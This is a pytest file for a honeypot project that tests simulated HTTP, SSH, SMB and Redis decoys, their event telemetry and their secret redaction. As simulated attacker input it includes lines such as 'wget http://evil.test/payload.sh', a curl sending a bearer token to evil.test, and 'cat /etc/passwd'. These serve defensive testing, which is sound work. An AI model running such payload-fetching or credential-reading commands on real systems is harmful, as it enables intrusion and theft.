"""Tests for HTTP, SSH, and SMB deception services and telemetry emission."""

from __future__ import annotations

import asyncio
import os
import subprocess
import sys
import threading
from pathlib import Path
from typing import Any

import asyncssh
import httpx
import pytest

PROJECT_ROOT = Path(__file__).resolve().parent.parent
if str(PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(PROJECT_ROOT))

from backend.models import HoneypotEventIn
from honeypots import common
from honeypots.http_decoy import create_http_decoy_app
from honeypots.redis_decoy import start_redis_decoy
from honeypots.smb_decoy import start_smb_decoy
from honeypots.ssh_decoy import simulate_shell_command, start_ssh_decoy
from protected_portal.server import create_portal_server


@pytest.fixture()
def captured_backend_posts(
    monkeypatch: pytest.MonkeyPatch,
) -> list[tuple[str, dict[str, Any]]]:
    """Intercept outbound POST requests from honeypots.common.emit_event."""
    recorded: list[tuple[str, dict[str, Any]]] = []
    real_post = httpx.AsyncClient.post

    async def _mock_post(
        self: httpx.AsyncClient,
        url: str | httpx.URL,
        *args: Any,
        **kwargs: Any,
    ) -> httpx.Response:
        url_str = str(url)
        if url_str.endswith("/api/events"):
            recorded.append((url_str, kwargs["json"]))
            return httpx.Response(status_code=201, json={"status": "accepted"})
        return await real_post(self, url, *args, **kwargs)

    monkeypatch.setattr(httpx.AsyncClient, "post", _mock_post)
    return recorded


def test_http_decoy_admin_and_env_emit_valid_events(
    captured_backend_posts: list[tuple[str, dict[str, Any]]],
) -> None:
    app = create_http_decoy_app(bind_host="10.10.10.1", bind_port=8088)

    async def _run() -> None:
        transport = httpx.ASGITransport(app=app, client=("10.10.10.10", 51234))
        async with httpx.AsyncClient(
            transport=transport,
            base_url="http://10.10.10.1:8088",
        ) as client:
            admin_resp = await client.get(
                "/admin",
                headers={"User-Agent": "curl/8.5.0"},
            )
            env_resp = await client.get(
                "/.env",
                headers={"User-Agent": "python-httpx/0.29"},
            )
            login_resp = await client.post(
                "/login",
                data={"username": "admin", "password": "synthetic-test-password"},
            )

        assert admin_resp.status_code == 401
        assert env_resp.status_code == 403
        assert login_resp.status_code == 401

    asyncio.run(_run())

    assert len(captured_backend_posts) == 3
    for url, payload in captured_backend_posts:
        assert url == "http://127.0.0.1:8000/api/events"
        parsed = HoneypotEventIn.model_validate(payload)
        assert parsed.honeypot_service == "http_decoy"
        assert parsed.target_ip == "10.10.10.1"
        assert parsed.target_port == 8088
        assert parsed.source_ip == "10.10.10.10"

    assert captured_backend_posts[0][1]["details"]["path"] == "/admin"
    assert captured_backend_posts[0][1]["details"]["status_code"] == 401
    assert captured_backend_posts[1][1]["details"]["path"] == "/.env"
    assert captured_backend_posts[1][1]["details"]["status_code"] == 403
    assert captured_backend_posts[2][1]["event_type"] == "http_credential_probe"
    assert captured_backend_posts[2][1]["details"]["credentials"] == {
        "username": "admin",
        "password": "[REDACTED]",
        "password_redacted": True,
        "password_length": len("synthetic-test-password"),
    }


def test_ssh_shell_simulates_commands_without_host_execution(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    def _forbid(*args: Any, **kwargs: Any) -> Any:
        raise AssertionError("Host OS command execution is strictly forbidden")

    monkeypatch.setattr(subprocess, "run", _forbid)
    monkeypatch.setattr(subprocess, "Popen", _forbid)
    monkeypatch.setattr(subprocess, "check_output", _forbid)
    monkeypatch.setattr(os, "system", _forbid)

    out_whoami, cwd, should_exit = simulate_shell_command("whoami")
    assert out_whoami.strip() == "root"
    assert cwd == "/root"
    assert should_exit is False

    out_passwd, _, _ = simulate_shell_command("cat /etc/passwd")
    assert "root:x:0:0:" in out_passwd
    assert "billing:x:1001:1001:" in out_passwd

    out_wget, _, _ = simulate_shell_command("wget http://evil.test/payload.sh")
    assert "http://evil.test/payload.sh" in out_wget
    assert "'payload.sh' saved" in out_wget

    out_exit, _, should_exit = simulate_shell_command("exit")
    assert "logout" in out_exit
    assert should_exit is True


def test_ssh_decoy_emits_login_and_command_events(
    captured_backend_posts: list[tuple[str, dict[str, Any]]],
) -> None:
    async def _run() -> None:
        server = await start_ssh_decoy(host="127.0.0.1", port=0)
        port = server.sockets[0].getsockname()[1]
        try:
            async with asyncssh.connect(
                "127.0.0.1",
                port=port,
                username="attacker",
                password="synthetic-password",
                known_hosts=None,
            ) as conn:
                result = await conn.run("whoami", check=True)
                assert result.stdout.strip() == "root"
            await asyncio.sleep(0.05)
        finally:
            server.close()
            await server.wait_closed()

    asyncio.run(_run())

    assert len(captured_backend_posts) == 2
    login_event = HoneypotEventIn.model_validate(captured_backend_posts[0][1])
    cmd_event = HoneypotEventIn.model_validate(captured_backend_posts[1][1])

    assert login_event.event_type == "ssh_login_attempt"
    assert login_event.details["username"] == "attacker"
    assert "password" not in login_event.details
    assert login_event.details["password_redacted"] is True
    assert login_event.details["password_length"] == len("synthetic-password")
    assert login_event.details["session_id"]

    assert cmd_event.event_type == "ssh_command"
    assert cmd_event.details["command"] == "whoami"
    assert cmd_event.details["session_id"] == login_event.details["session_id"]
    assert cmd_event.details["timestamp"]


def test_smb_decoy_extracts_share_probe_and_emits_event(
    captured_backend_posts: list[tuple[str, dict[str, Any]]],
) -> None:
    async def _run() -> None:
        server = await start_smb_decoy(host="127.0.0.1", port=0)
        port = server.sockets[0].getsockname()[1]
        try:
            reader, writer = await asyncio.open_connection("127.0.0.1", port)
            smb_probe_bytes = (
                b"\x00\x00\x00\x45\xffSMB\x75\x00\x00\x00\x00"
                b"\\\\10.10.10.1\\Billing\x00IPC$\x00"
            )
            writer.write(smb_probe_bytes)
            await writer.drain()
            writer.write_eof()
            await reader.read()
            writer.close()
            await writer.wait_closed()
        finally:
            server.close()
            await server.wait_closed()

    asyncio.run(_run())

    assert len(captured_backend_posts) == 1
    url, payload = captured_backend_posts[0]
    assert url == "http://127.0.0.1:8000/api/events"

    parsed = HoneypotEventIn.model_validate(payload)
    assert parsed.honeypot_service == "smb_decoy"
    assert parsed.event_type == "smb_probe"
    assert "Billing" in parsed.details["shares"]
    assert "IPC$" in parsed.details["shares"]
    assert "extracted_strings" not in parsed.details
    assert parsed.details["protocol"] == "SMB1"


def test_emit_event_logs_warning_when_backend_unreachable(
    monkeypatch: pytest.MonkeyPatch,
    caplog: pytest.LogCaptureFixture,
) -> None:
    class FailingClient:
        def __init__(self, *args: Any, **kwargs: Any) -> None:
            pass

        async def __aenter__(self) -> FailingClient:
            return self

        async def __aexit__(self, *args: Any) -> None:
            return None

        async def post(self, url: str, json: dict[str, Any], **kwargs: Any) -> Any:
            raise httpx.ConnectError("connection refused")

    monkeypatch.setattr(common.httpx, "AsyncClient", FailingClient)

    event = HoneypotEventIn(
        source_ip="10.10.10.10",
        target_ip="10.10.10.1",
        target_port=4450,
        honeypot_service="smb_decoy",
        event_type="smb_probe",
    )

    with caplog.at_level("WARNING"):
        ok = asyncio.run(common.emit_event(event))

    assert ok is False
    assert "Backend unreachable" in caplog.text


def test_redis_decoy_resp_commands_redaction_and_event_emission(
    captured_backend_posts: list[tuple[str, dict[str, Any]]],
) -> None:
    async def _run() -> None:
        server = await start_redis_decoy(host="127.0.0.1", port=0)
        port = server.sockets[0].getsockname()[1]
        try:
            reader, writer = await asyncio.open_connection("127.0.0.1", port)

            # RESP PING
            writer.write(b"*1\r\n$4\r\nPING\r\n")
            await writer.drain()
            pong = await asyncio.wait_for(reader.read(256), timeout=2.0)
            assert pong == b"+PONG\r\n"

            # RESP AUTH (password must be redacted in emitted event)
            writer.write(b"*2\r\n$4\r\nAUTH\r\n$15\r\nsupersecretpass\r\n")
            await writer.drain()
            auth_reply = await asyncio.wait_for(reader.read(256), timeout=2.0)
            assert auth_reply == b"-ERR invalid password\r\n"

            # RESP INFO
            writer.write(b"*1\r\n$4\r\nINFO\r\n")
            await writer.drain()
            info_reply = await asyncio.wait_for(reader.read(1024), timeout=2.0)
            assert b"redis_version:7.2.4" in info_reply

            writer.write(b"QUIT\r\n")
            await writer.drain()
            await asyncio.wait_for(reader.read(256), timeout=2.0)
            writer.close()
            await writer.wait_closed()
        finally:
            server.close()
            await server.wait_closed()

    asyncio.run(_run())

    assert len(captured_backend_posts) == 4
    auth_event = HoneypotEventIn.model_validate(captured_backend_posts[1][1])
    assert auth_event.honeypot_service == "redis_decoy"
    assert auth_event.event_type == "redis_probe"
    assert auth_event.details["command"] == "AUTH"
    assert auth_event.details["password_redacted"] is True
    assert auth_event.details["password_length"] == len("supersecretpass")
    assert "supersecretpass" not in str(auth_event.details)

    info_event = HoneypotEventIn.model_validate(captured_backend_posts[2][1])
    assert info_event.details["command"] == "INFO"


def test_protected_portal_heartbeat_returns_200_json() -> None:
    server = create_portal_server(host="127.0.0.1", port=0)
    port = server.server_address[1]
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        hb = httpx.get(f"http://127.0.0.1:{port}/api/heartbeat", timeout=2.0)
        assert hb.status_code == 200
        data = hb.json()
        assert data["status"] == "online"
        assert data["server"] == "Clinic Billing Server"
        assert data["timestamp"].endswith("Z")

        home = httpx.get(f"http://127.0.0.1:{port}/", timeout=2.0)
        assert home.status_code == 200
        assert "Community Clinic Patient" in home.text
        assert "/api/heartbeat" in home.text
    finally:
        server.shutdown()
        server.server_close()
        thread.join(timeout=2.0)


def test_recursive_telemetry_sanitization_and_http_secret_redaction(
    captured_backend_posts: list[tuple[str, dict[str, Any]]],
) -> None:
    app = create_http_decoy_app(bind_host="10.10.10.1", bind_port=8088)

    async def _run() -> None:
        transport = httpx.ASGITransport(app=app, client=("10.10.10.10", 51999))
        async with httpx.AsyncClient(
            transport=transport,
            base_url="http://10.10.10.1:8088",
        ) as client:
            await client.post(
                "/api/patients?token=query-secret-1&api_key=query-key-2&page=1",
                json={
                    "nested": {
                        "access_token": "nested-access-tok",
                        "client_secret": "nested-client-sec",
                        "note": "x" * 400,
                    },
                    "items": [
                        {"authorization": "Bearer array-auth-tok"},
                        {"passwd": "array-password-val"},
                    ],
                },
            )
            await client.post(
                "/login",
                content=b"raw-unparsed-super-secret-body",
                headers={"Content-Type": "text/plain"},
            )

    asyncio.run(_run())

    assert len(captured_backend_posts) == 2
    nested_payload = captured_backend_posts[0][1]["details"]
    serialized_nested = str(nested_payload)
    for leaked in (
        "query-secret-1",
        "query-key-2",
        "nested-access-tok",
        "nested-client-sec",
        "array-auth-tok",
        "array-password-val",
    ):
        assert leaked not in serialized_nested

    assert nested_payload["query_param_keys"] == ["token", "api_key", "page"]
    assert "query_params" not in nested_payload
    assert nested_payload["credentials"]["nested"]["access_token"] == "[REDACTED]"
    assert nested_payload["credentials"]["nested"]["client_secret"] == "[REDACTED]"
    assert nested_payload["credentials"]["nested"]["note"].endswith("...[TRUNCATED]")
    assert nested_payload["credentials"]["items"][0]["authorization"] == "[REDACTED]"
    assert nested_payload["credentials"]["items"][1]["passwd"] == "[REDACTED]"

    raw_payload = captured_backend_posts[1][1]["details"]
    assert "raw-unparsed-super-secret-body" not in str(raw_payload)
    assert "credentials" not in raw_payload
    assert raw_payload["body_meta"]["content_type"] == "text/plain"
    assert raw_payload["body_meta"]["body_length"] == len(b"raw-unparsed-super-secret-body")


def test_decoy_redaction_edge_cases_across_all_four_services(
    captured_backend_posts: list[tuple[str, dict[str, Any]]],
) -> None:
    secret = "SYNTH_SUPER_SECRET_99182"

    # 1. HTTP: raw text/plain, malformed JSON, query param values (even non-secret key)
    http_app = create_http_decoy_app(bind_host="10.10.10.1", bind_port=8088)

    async def _run_http() -> None:
        transport = httpx.ASGITransport(app=http_app, client=("10.10.10.10", 51200))
        async with httpx.AsyncClient(
            transport=transport, base_url="http://10.10.10.1:8088"
        ) as client:
            await client.post(
                f"/login?note={secret}&tab=main",
                content=f"body={secret}".encode("utf-8"),
                headers={"Content-Type": "text/plain"},
            )
            await client.post(
                "/admin",
                content=f'{{"broken": "{secret}'.encode("utf-8"),
                headers={"Content-Type": "application/json"},
            )

    asyncio.run(_run_http())

    # 2. Redis: HELLO ... AUTH <pw> and SET token <value>
    async def _run_redis() -> None:
        server = await start_redis_decoy(host="127.0.0.1", port=0)
        port = server.sockets[0].getsockname()[1]
        try:
            reader, writer = await asyncio.open_connection("127.0.0.1", port)
            writer.write(f"HELLO 3 AUTH default {secret}\r\n".encode("utf-8"))
            await writer.drain()
            await asyncio.wait_for(reader.read(512), timeout=2.0)
            writer.write(f"SET token {secret}\r\n".encode("utf-8"))
            await writer.drain()
            await asyncio.wait_for(reader.read(512), timeout=2.0)
            writer.close()
            await writer.wait_closed()
        finally:
            server.close()
            await server.wait_closed()

    asyncio.run(_run_redis())

    # 3. SSH: inline credentials in commands
    async def _run_ssh() -> None:
        server = await start_ssh_decoy(host="127.0.0.1", port=0)
        port = server.sockets[0].getsockname()[1]
        try:
            async with asyncssh.connect(
                "127.0.0.1",
                port=port,
                username="root",
                password=secret,
                known_hosts=None,
            ) as conn:
                for cmd in (
                    f"mysql -u root -p{secret}",
                    f"app --password={secret}",
                    f"curl -H 'Authorization: Bearer {secret}' http://evil.test/",
                    f"export token={secret}",
                ):
                    await conn.run(cmd, check=False)
            await asyncio.sleep(0.05)
        finally:
            server.close()
            await server.wait_closed()

    asyncio.run(_run_ssh())

    # 4. SMB: raw bytes with arbitrary payload string + known share
    async def _run_smb() -> None:
        server = await start_smb_decoy(host="127.0.0.1", port=0)
        port = server.sockets[0].getsockname()[1]
        try:
            reader, writer = await asyncio.open_connection("127.0.0.1", port)
            writer.write(
                f"\x00\x00\x00\x45\xffSMB\\\\10.10.10.1\\Billing\x00{secret}\x00".encode("latin1")
            )
            await writer.drain()
            writer.write_eof()
            await reader.read()
            writer.close()
            await writer.wait_closed()
        finally:
            server.close()
            await server.wait_closed()

    asyncio.run(_run_smb())

    assert len(captured_backend_posts) >= 8
    for _url, payload in captured_backend_posts:
        assert secret not in str(payload), f"Secret leaked in event: {payload}"

    # Verify HTTP raw/malformed bodies only store content_type + body_length (no raw body)
    http_text_details = captured_backend_posts[0][1]["details"]
    assert "raw_body" not in str(http_text_details)
    assert http_text_details["body_meta"]["content_type"] == "text/plain"
    assert http_text_details["body_meta"]["body_length"] > 0
    assert http_text_details["query_param_keys"] == ["note", "tab"]

    http_bad_json_details = captured_backend_posts[1][1]["details"]
    assert http_bad_json_details["body_meta"]["content_type"] == "application/json"

    # Verify Redis stores only command name and arg count
    redis_hello = captured_backend_posts[2][1]["details"]
    assert redis_hello["command"] == "HELLO"
    assert redis_hello["arg_count"] == 4
    assert "args" not in redis_hello

    redis_set = captured_backend_posts[3][1]["details"]
    assert redis_set["command"] == "SET"
    assert redis_set["arg_count"] == 2
    assert "args" not in redis_set

    # Verify SMB omits arbitrary extracted_strings
    smb_details = captured_backend_posts[-1][1]["details"]
    assert "extracted_strings" not in smb_details
    assert "Billing" in smb_details["shares"]
    assert smb_details["bytes_received"] > 0
